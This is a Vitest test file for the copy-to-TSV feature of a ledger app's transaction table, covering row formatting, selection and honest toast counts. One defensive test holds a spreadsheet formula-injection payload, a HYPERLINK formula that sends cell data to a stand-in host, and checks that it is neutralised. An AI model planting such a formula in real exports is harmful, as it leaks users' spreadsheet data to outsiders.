// [L9-15] [INV-06] ⌘C in the DataTable (S0223; A-transactions.md Part B, B.1.4 "⌘C"), pure: the TSV a spreadsheet
// reads (a header line, one line per posting with the transaction's own values repeated, amounts as plain decimals,
// tabs and line breaks inside a value as spaces), which blocks are copied, and a toast that claims exactly what was
// written (technical review T3).
import { defineComponent } from 'vue'
import { describe, expect, it } from 'vitest'

import { copyPlan, tsv } from '../../../../src/components/app/table/copy'
import { emptySelection, selectAllMatching, toggle } from '../../../../src/components/app/table/selection'
import type { TableBlock, TableColumn } from '../../../../src/components/app/table/types'

interface Txn {
  date: string
  payee: string
}
interface Posting {
  account: string
  amount: string
  currency: string
}
const Cell = defineComponent({ render: () => null })
const COLUMNS: TableColumn<Txn, Posting>[] = [
  {
    id: 'date',
    header: 'Date',
    scope: 'block',
    kind: 'text',
    width: { initial: 120, min: 90 },
    cell: Cell,
    copyText: (b) => b.date,
  },
  {
    id: 'payee',
    header: 'Payee',
    scope: 'block',
    kind: 'text',
    width: { initial: 150, min: 80 },
    cell: Cell,
    copyText: (b) => b.payee,
  },
  {
    id: 'account',
    header: 'Account',
    scope: 'line',
    kind: 'text',
    width: { initial: 180, min: 100 },
    cell: Cell,
    copyText: (_b, l) => l?.account ?? '',
  },
  {
    id: 'amount',
    header: 'Amount',
    scope: 'line',
    kind: 'number',
    width: { initial: 100, min: 80 },
    align: 'end',
    cell: Cell,
    copyText: (_b, l) => l?.amount ?? '',
  },
]
const block = (id: string, payee: string, amount: string): TableBlock<Txn, Posting> => ({
  id,
  block: { date: '2026-11-29', payee },
  lines: [
    { account: 'Expenses:Food', amount, currency: 'EUR' },
    { account: 'Assets:Bank', amount: amount.startsWith('-') ? amount.slice(1) : `-${amount}`, currency: 'EUR' },
  ],
})
const LOADED = [
  block('t1', 'Market Hall', '84.30'),
  block('t2', 'City\tPower\nLtd', '1234567.50'),
  block('t3', 'X', '1'),
]
const NOUN = { one: 'transaction', other: 'transactions' }

describe('the TSV', () => {
  it('has a header line, then one line per posting with the transaction’s values repeated', () => {
    expect(tsv(COLUMNS, LOADED.slice(0, 1))).toBe(
      'Date\tPayee\tAccount\tAmount\n' +
        '2026-11-29\tMarket Hall\tExpenses:Food\t84.30\n' +
        '2026-11-29\tMarket Hall\tAssets:Bank\t-84.30\n',
    )
  })
  it('writes amounts as the plain decimal (no grouping, the ASCII minus) and flattens tabs and line breaks', () => {
    const text = tsv(COLUMNS, LOADED.slice(1, 2))
    expect(text).toContain('\tCity Power Ltd\tExpenses:Food\t1234567.50\n')
    expect(text).toContain('\t-1234567.50\n')
    expect(text).not.toContain('−')
    expect(text).not.toContain('1,234')
  })
})

describe('must not pass (V2, INV-09): ledger text a spreadsheet would run as a formula', () => {
  const payee = (p: string) =>
    tsv(COLUMNS, [{ ...block('t9', p, '-84.30') }])
      .split('\n')[1]
      ?.split('\t')[1]
  it('a text value starting with = + - @ is written as text (a leading apostrophe)', () => {
    expect(payee('=HYPERLINK("http://x.example/?"&A1,"Refund")')).toBe('\'=HYPERLINK("http://x.example/?"&A1,"Refund")')
    expect(payee('+1 refund')).toBe("'+1 refund")
    expect(payee('-CASH-')).toBe("'-CASH-")
    expect(payee('@SUM(A1)')).toBe("'@SUM(A1)")
  })
  it('a leading tab or carriage return is neutralised before it is flattened to a space', () => {
    expect(payee('\t=1+1')).toBe("' =1+1")
    expect(payee('\r=1+1')).toBe("' =1+1")
  })
  it('an ordinary text and a number column are written unchanged (a negative amount keeps its -)', () => {
    const line = tsv(COLUMNS, [block('t9', 'Market Hall', '-84.30')]).split('\n')[1]
    expect(line).toBe('2026-11-29\tMarket Hall\tExpenses:Food\t-84.30')
  })
})

describe('what is copied, and what the toast says', () => {
  it('the selected loaded blocks, in the table’s order', () => {
    let s = toggle(emptySelection('r'), 't3')
    s = toggle(s, 't1')
    const plan = copyPlan(LOADED, s, 't2', 3, NOUN)
    expect(plan?.blocks.map((b) => b.id)).toEqual(['t1', 't3'])
    expect(plan?.copied).toBe('Copied 2 transactions.')
  })
  it('else the active block', () => {
    const plan = copyPlan(LOADED, emptySelection('r'), 't2', 3, NOUN)
    expect(plan?.blocks.map((b) => b.id)).toEqual(['t2'])
    expect(plan?.copied).toBe('Copied 1 transaction.')
  })
  it('nothing when nothing is active or selected', () => {
    expect(copyPlan(LOADED, emptySelection('r'), null, 3, NOUN)).toBeNull()
    expect(copyPlan(LOADED, emptySelection('r'), 'gone', 3, NOUN)).toBeNull()
  })
  it('a selection with none of it loaded copies nothing, and never the active block instead', () => {
    expect(copyPlan(LOADED, toggle(emptySelection('r'), 'far-away'), 't1', 3, NOUN)).toBeNull()
  })
  it('"all matching" with every selected block loaded says the plain count', () => {
    const plan = copyPlan(LOADED, selectAllMatching('r'), null, 3, NOUN)
    expect(plan?.copied).toBe('Copied 3 transactions.')
  })
})

describe('must not pass (T3): a count that claims rows that were not loaded', () => {
  it('"Copied 100 of 4,213 selected transactions (only the loaded rows)."', () => {
    const loaded = Array.from({ length: 100 }, (_, i) => block(`t${String(i)}`, 'P', '1.00'))
    const plan = copyPlan(loaded, selectAllMatching('r'), null, 4213, NOUN)
    expect(plan?.blocks).toHaveLength(100)
    expect(plan?.copied).toBe('Copied 100 of 4,213 selected transactions (only the loaded rows).')
    expect(plan?.copied).not.toMatch(/^Copied 4,213/)
  })
})

describe('must not pass (S0233, the S0223 verifier’s Q1): selected ids that are not loaded', () => {
  it('"Copied 2 of 5 selected transactions (only the loaded rows)." when 2 of 5 selected ids are loaded', () => {
    let s = emptySelection('r')
    for (const id of ['t1', 't3', 'far-1', 'far-2', 'far-3']) s = toggle(s, id)
    const plan = copyPlan(LOADED, s, null, 3, NOUN)
    expect(plan?.blocks.map((b) => b.id)).toEqual(['t1', 't3'])
    expect(plan?.copied).toBe('Copied 2 of 5 selected transactions (only the loaded rows).')
    expect(plan?.copied).not.toBe('Copied 2 transactions.')
  })
})

describe('[BL-0442] blocks of two kinds (S0255; the Activity list: changes and outside changes)', () => {
  const OUTSIDE = { one: 'outside change', other: 'outside changes' }
  const CHANGE = { one: 'change', other: 'changes' }
  const nounOf = (b: Txn) => (b.payee === 'outside' ? OUTSIDE : CHANGE)
  const rows = [
    block('c1', 'P', '1'),
    block('o1', 'outside', '0'),
    block('c2', 'P', '1'),
    block('c3', 'P', '1'),
    block('o2', 'outside', '0'),
  ]
  it('must not pass: an outside row copied as a change', () => {
    const plan = copyPlan(rows, emptySelection('r'), 'o1', 5, CHANGE, nounOf)
    expect(plan?.copied).toBe('Copied 1 outside change.')
  })
  // @regression-guard (S0255): the controls of this group (one kind; no kinds given) held on the base
  it('one kind alone says that kind', () => {
    expect(copyPlan(rows, emptySelection('r'), 'c1', 5, CHANGE, nounOf)?.copied).toBe('Copied 1 change.')
  })
  it('must not pass: "Copied 5 changes." for 3 changes and 2 outside rows', () => {
    const plan = copyPlan(rows, selectAllMatching('r'), null, 5, CHANGE, nounOf)
    expect(plan?.copied).toBe('Copied 3 changes and 2 outside changes.')
  })
  it('a selection over rows not loaded names the rows, never a count of changes it cannot tell', () => {
    const plan = copyPlan(rows, selectAllMatching('r'), null, 30, CHANGE, nounOf)
    expect(plan?.copied).toBe('Copied 3 changes and 2 outside changes of 30 selected rows (only the loaded rows).')
  })
  it('without the kinds, the one noun as before', () => {
    expect(copyPlan(rows, selectAllMatching('r'), null, 5, CHANGE)?.copied).toBe('Copied 5 changes.')
  })
})
